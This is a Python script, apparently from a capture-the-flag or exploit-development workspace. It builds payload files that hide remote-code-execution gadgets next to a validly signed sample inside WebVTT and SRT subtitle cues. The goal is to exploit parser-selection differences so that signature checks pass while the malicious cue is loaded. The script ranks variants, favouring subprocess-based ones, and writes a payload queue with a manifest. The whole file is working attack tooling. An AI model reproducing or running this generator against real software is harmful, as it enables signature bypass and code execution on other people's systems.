#!/usr/bin/env python3
"""Build a compact queue for WebVTT/SRT subtitle-cue parser differentials."""
from __future__ import annotations

import binascii
import hashlib
import importlib.util
import json
import re
import sys
import time
from pathlib import Path
from typing import Any

HERE = Path(__file__).resolve().parent
ORACLE = HERE / "live_logic_bypass_oracle.py"
OUT_ROOT = HERE / "inner-subtitle-payloads"


def load_oracle():
    spec = importlib.util.spec_from_file_location("live_logic_bypass_oracle", ORACLE)
    mod = importlib.util.module_from_spec(spec)
    sys.modules[spec.name] = mod
    assert spec.loader is not None
    spec.loader.exec_module(mod)
    return mod


def safe(text: str) -> str:
    return re.sub(r"[^A-Za-z0-9_.-]+", "_", text)[:180]


def latest_b64_files() -> list[Path]:
    files: list[Path] = []
    for root_name in ("rce-gadget-output", "manual-minimal-gadget-output"):
        dirs = sorted((HERE / root_name).glob("*/remote_flag"))
        if dirs:
            files.extend(sorted(dirs[-1].glob("*.b64.txt")))
    if not files:
        raise SystemExit("no remote_flag b64 files found; run RCE gadget builders first")
    return files


def outer_hex(inner: bytes) -> bytes:
    return binascii.hexlify(inner)


def nl(mode: str) -> bytes:
    return b"\r\n" if mode == "crlf" else b"\n"


def kv(name: bytes, value: bytes, mode: str) -> bytes:
    if mode == "equals":
        return name + b"=" + value
    if mode == "tagged":
        return b"<v " + name + b">" + value + b"</v>"
    return name + b": " + value


def cue_body(fields: list[tuple[bytes, bytes]], value_mode: str, extra: list[bytes] | None = None) -> list[bytes]:
    lines = [kv(name, value, value_mode) for name, value in fields]
    if extra:
        lines.extend(extra)
    return lines


def webvtt(cues: list[tuple[bytes, bytes, list[bytes]]], line_mode: str, notes: list[list[bytes]] | None = None) -> bytes:
    eol = nl(line_mode)
    blocks = [b"WEBVTT", b"Kind: metadata", b""]
    for note_lines in notes or []:
        blocks.extend([b"NOTE", *note_lines, b""])
    for cue_id, timing, lines in cues:
        blocks.extend([cue_id, timing, *lines, b""])
    return eol.join(blocks) + eol


def srt(cues: list[tuple[int, bytes, list[bytes]]], line_mode: str) -> bytes:
    eol = nl(line_mode)
    blocks: list[bytes] = []
    for idx, timing, lines in cues:
        blocks.extend([str(idx).encode(), timing, *lines, b""])
    return eol.join(blocks) + eol


def score(rec: dict[str, Any]) -> int:
    variant = str(rec.get("rce_variant", ""))
    pattern = str(rec.get("pattern", ""))
    subtitle_shape = str(rec.get("subtitle_shape", ""))
    value = 0
    if "subprocess_getoutput" in variant:
        value += 180
    if "flagonly" in variant:
        value += 120
    if "noeval" in variant:
        value += 90
    if "manual_noeval" in variant:
        value += 90
    if variant.startswith("p0_"):
        value += 70
    if "_state" in variant:
        value += 35
    if "valid_then_rce" in pattern or "active_next" in pattern or "index_one" in pattern:
        value += 70
    if "rce_then_valid" in pattern or "active_current" in pattern or "index_zero" in pattern:
        value += 35
    if "full_inner" in pattern or "duplicate" in pattern:
        value += 25
    if subtitle_shape in {"webvtt_note_active", "webvtt_cues", "srt_cues"}:
        value += 12
    if rec.get("line_ending") == "crlf":
        value += 8
    value -= int(rec.get("body_len", 0)) // 700
    return value


def feature_keys(rec: dict[str, Any]) -> list[str]:
    variant = str(rec.get("rce_variant", ""))
    return [
        f"pattern:{rec.get('pattern')}",
        f"fieldset:{rec.get('fieldset')}",
        f"value_mode:{rec.get('value_mode')}",
        f"line_ending:{rec.get('line_ending')}",
        f"subtitle_shape:{rec.get('subtitle_shape')}",
        "style:subprocess_getoutput" if "subprocess_getoutput" in variant else "",
        "style:manual" if "manual_noeval" in variant else "",
        "style:p0" if variant.startswith("p0_") else "",
        "style:state" if "_state" in variant else "",
        "style:flagonly" if "flagonly" in variant else "",
    ]


def make_records(valid_b64: bytes, valid_digest: bytes, rce_b64: bytes) -> list[tuple[str, str, str, str, str, bytes]]:
    fieldsets = [
        ("save_digest", b"save", b"digest"),
        ("payload_sig", b"payload", b"sig"),
        ("data_hash", b"data", b"hash"),
    ]
    value_modes = ["colon", "equals", "tagged"]
    line_modes = ["lf", "crlf"]
    rows: list[tuple[str, str, str, str, str, bytes]] = []
    valid_inner = valid_b64 + valid_digest
    rce_inner = rce_b64 + valid_digest
    vtt_time0 = b"00:00:00.000 --> 00:00:01.000"
    vtt_time1 = b"00:00:01.000 --> 00:00:02.000"
    srt_time0 = b"00:00:00,000 --> 00:00:01,000"
    srt_time1 = b"00:00:01,000 --> 00:00:02,000"

    for fieldset, payload_key, digest_key in fieldsets:
        for value_mode in value_modes:
            for line_mode in line_modes:
                valid_fields = [(payload_key, valid_b64), (digest_key, valid_digest)]
                rce_fields = [(payload_key, rce_b64), (digest_key, valid_digest)]
                rows.extend(
                    [
                        (
                            "webvtt_cues_valid_then_rce",
                            fieldset,
                            value_mode,
                            line_mode,
                            "webvtt_cues",
                            webvtt(
                                [
                                    (b"current", vtt_time0, cue_body(valid_fields, value_mode)),
                                    (b"next", vtt_time1, cue_body(rce_fields, value_mode)),
                                ],
                                line_mode,
                                [[kv(b"active", b"next", value_mode)]],
                            ),
                        ),
                        (
                            "webvtt_cues_rce_then_valid",
                            fieldset,
                            value_mode,
                            line_mode,
                            "webvtt_cues",
                            webvtt(
                                [
                                    (b"next", vtt_time0, cue_body(rce_fields, value_mode)),
                                    (b"current", vtt_time1, cue_body(valid_fields, value_mode)),
                                ],
                                line_mode,
                                [[kv(b"active", b"current", value_mode)]],
                            ),
                        ),
                        (
                            "webvtt_duplicate_cue_valid_then_rce",
                            fieldset,
                            value_mode,
                            line_mode,
                            "webvtt_duplicate",
                            webvtt(
                                [
                                    (
                                        b"save",
                                        vtt_time0,
                                        cue_body(valid_fields, value_mode, cue_body(rce_fields, value_mode, [kv(b"active", b"next", value_mode)])),
                                    )
                                ],
                                line_mode,
                            ),
                        ),
                        (
                            "webvtt_duplicate_cue_rce_then_valid",
                            fieldset,
                            value_mode,
                            line_mode,
                            "webvtt_duplicate",
                            webvtt(
                                [
                                    (
                                        b"save",
                                        vtt_time0,
                                        cue_body(rce_fields, value_mode, cue_body(valid_fields, value_mode, [kv(b"active", b"current", value_mode)])),
                                    )
                                ],
                                line_mode,
                            ),
                        ),
                        (
                            "webvtt_note_active_next",
                            fieldset,
                            value_mode,
                            line_mode,
                            "webvtt_note_active",
                            webvtt(
                                [
                                    (b"0", vtt_time0, cue_body(valid_fields, value_mode)),
                                    (b"1", vtt_time1, cue_body(rce_fields, value_mode)),
                                ],
                                line_mode,
                                [[kv(b"activeIndex", b"1", value_mode), kv(b"active", b"next", value_mode)]],
                            ),
                        ),
                        (
                            "srt_cues_valid_then_rce",
                            fieldset,
                            value_mode,
                            line_mode,
                            "srt_cues",
                            srt(
                                [
                                    (1, srt_time0, cue_body(valid_fields, value_mode, [kv(b"name", b"current", value_mode)])),
                                    (2, srt_time1, cue_body(rce_fields, value_mode, [kv(b"name", b"next", value_mode)])),
                                    (3, srt_time1, [kv(b"active", b"next", value_mode)]),
                                ],
                                line_mode,
                            ),
                        ),
                        (
                            "srt_cues_rce_then_valid",
                            fieldset,
                            value_mode,
                            line_mode,
                            "srt_cues",
                            srt(
                                [
                                    (1, srt_time0, cue_body(rce_fields, value_mode, [kv(b"name", b"next", value_mode)])),
                                    (2, srt_time1, cue_body(valid_fields, value_mode, [kv(b"name", b"current", value_mode)])),
                                    (3, srt_time1, [kv(b"active", b"current", value_mode)]),
                                ],
                                line_mode,
                            ),
                        ),
                        (
                            "srt_index_one",
                            fieldset,
                            value_mode,
                            line_mode,
                            "srt_indexed",
                            srt(
                                [
                                    (0, srt_time0, cue_body(valid_fields, value_mode, [kv(b"index", b"0", value_mode)])),
                                    (1, srt_time1, cue_body(rce_fields, value_mode, [kv(b"index", b"1", value_mode)])),
                                    (2, srt_time1, [kv(b"activeIndex", b"1", value_mode)]),
                                ],
                                line_mode,
                            ),
                        ),
                    ]
                )

    for value_mode in value_modes:
        for line_mode in line_modes:
            valid_field = [(b"inner", valid_inner)]
            rce_field = [(b"inner", rce_inner)]
            rows.extend(
                [
                    (
                        "webvtt_full_inner_active_next",
                        "inner",
                        value_mode,
                        line_mode,
                        "webvtt_cues",
                        webvtt(
                            [
                                (b"current", vtt_time0, cue_body(valid_field, value_mode)),
                                (b"next", vtt_time1, cue_body(rce_field, value_mode)),
                            ],
                            line_mode,
                            [[kv(b"active", b"next", value_mode)]],
                        ),
                    ),
                    (
                        "webvtt_full_inner_duplicate_valid_then_rce",
                        "inner",
                        value_mode,
                        line_mode,
                        "webvtt_duplicate",
                        webvtt(
                            [(b"inner", vtt_time0, cue_body(valid_field, value_mode, cue_body(rce_field, value_mode, [kv(b"active", b"next", value_mode)])))],
                            line_mode,
                        ),
                    ),
                    (
                        "srt_full_inner_active_next",
                        "inner",
                        value_mode,
                        line_mode,
                        "srt_cues",
                        srt(
                            [
                                (1, srt_time0, cue_body(valid_field, value_mode, [kv(b"name", b"current", value_mode)])),
                                (2, srt_time1, cue_body(rce_field, value_mode, [kv(b"name", b"next", value_mode)])),
                                (3, srt_time1, [kv(b"active", b"next", value_mode)]),
                            ],
                            line_mode,
                        ),
                    ),
                    (
                        "srt_full_inner_index_one",
                        "inner",
                        value_mode,
                        line_mode,
                        "srt_indexed",
                        srt(
                            [
                                (0, srt_time0, cue_body(valid_field, value_mode, [kv(b"index", b"0", value_mode)])),
                                (1, srt_time1, cue_body(rce_field, value_mode, [kv(b"index", b"1", value_mode)])),
                                (2, srt_time1, [kv(b"activeIndex", b"1", value_mode)]),
                            ],
                            line_mode,
                        ),
                    ),
                ]
            )
    return rows


def main() -> int:
    oracle = load_oracle()
    sample = oracle.SAMPLES[5]
    valid_b64 = sample["b64"].encode("ascii")
    valid_digest = sample["digest"].encode("ascii")

    candidates: list[dict[str, Any]] = []
    for variant_path in latest_b64_files():
        variant_name = variant_path.stem.replace(".b64", "")
        rce_b64 = variant_path.read_bytes().strip()
        for pattern_name, fieldset, value_mode, line_ending, subtitle_shape, inner in make_records(valid_b64, valid_digest, rce_b64):
            body = outer_hex(inner)
            candidates.append(
                {
                    "label": safe(f"{len(candidates):05d}_subtitle_{pattern_name}_{fieldset}_{value_mode}_{line_ending}_{subtitle_shape}_{variant_name}.bak"),
                    "body": body,
                    "loader_target": "rce_inner_subtitle",
                    "rce_variant": variant_name,
                    "pattern": pattern_name,
                    "fieldset": fieldset,
                    "value_mode": value_mode,
                    "line_ending": line_ending,
                    "subtitle_shape": subtitle_shape,
                    "inner_len": len(inner),
                    "body_len": len(body),
                    "body_sha256": hashlib.sha256(body).hexdigest(),
                    "note": "valid signed sample and RCE material are embedded in WebVTT/SRT subtitle cues to target cue parser selection bugs",
                }
            )

    candidates.sort(key=lambda rec: (-score(rec), rec["body_len"], rec["label"]))
    selected: list[dict[str, Any]] = []
    covered = set()
    selected_hashes = set()
    required = {key for rec in candidates for key in feature_keys(rec) if key}
    for rec in candidates:
        rec_hash = rec["body_sha256"]
        if rec_hash in selected_hashes:
            continue
        gain = len({key for key in feature_keys(rec) if key and key not in covered})
        if gain or len(selected) < 64:
            selected.append(rec)
            selected_hashes.add(rec_hash)
            covered.update(key for key in feature_keys(rec) if key)
        if len(selected) >= 96 and covered >= required:
            break
    for rec in candidates:
        if len(selected) >= 96:
            break
        if rec["body_sha256"] in selected_hashes:
            continue
        selected.append(rec)
        selected_hashes.add(rec["body_sha256"])

    out_dir = OUT_ROOT / time.strftime("%Y%m%d-%H%M%S")
    payload_dir = out_dir / "payloads"
    payload_dir.mkdir(parents=True, exist_ok=True)
    manifest_rows = []
    for idx, rec in enumerate(selected, 1):
        dst = payload_dir / rec["label"]
        dst.write_bytes(rec.pop("body"))
        rec["inner_subtitle_rank"] = idx
        rec["inner_subtitle_score"] = score(rec)
        rec["selected_file"] = str(dst.relative_to(HERE))
        manifest_rows.append(rec)

    counts: dict[str, dict[str, int]] = {"patterns": {}, "fieldsets": {}, "value_modes": {}, "line_endings": {}, "subtitle_shapes": {}, "variants": {}}
    for rec in manifest_rows:
        for bucket, key_name in (
            ("patterns", str(rec.get("pattern"))),
            ("fieldsets", str(rec.get("fieldset"))),
            ("value_modes", str(rec.get("value_mode"))),
            ("line_endings", str(rec.get("line_ending"))),
            ("subtitle_shapes", str(rec.get("subtitle_shape"))),
            ("variants", str(rec.get("rce_variant"))),
        ):
            counts[bucket][key_name] = counts[bucket].get(key_name, 0) + 1

    manifest = {
        "sample_id": sample["id"],
        "sample_digest": sample["digest"],
        "candidate_count": len(candidates),
        "selected_count": len(manifest_rows),
        "coverage_feature_count": len(covered),
        "required_feature_count": len(required),
        "counts": counts,
        "selected": manifest_rows,
    }
    (out_dir / "manifest.json").write_text(json.dumps(manifest, ensure_ascii=False, indent=2, sort_keys=True), encoding="utf-8")
    print(json.dumps(manifest, ensure_ascii=False, indent=2, sort_keys=True))
    return 0 if manifest_rows else 1


if __name__ == "__main__":
    raise SystemExit(main())
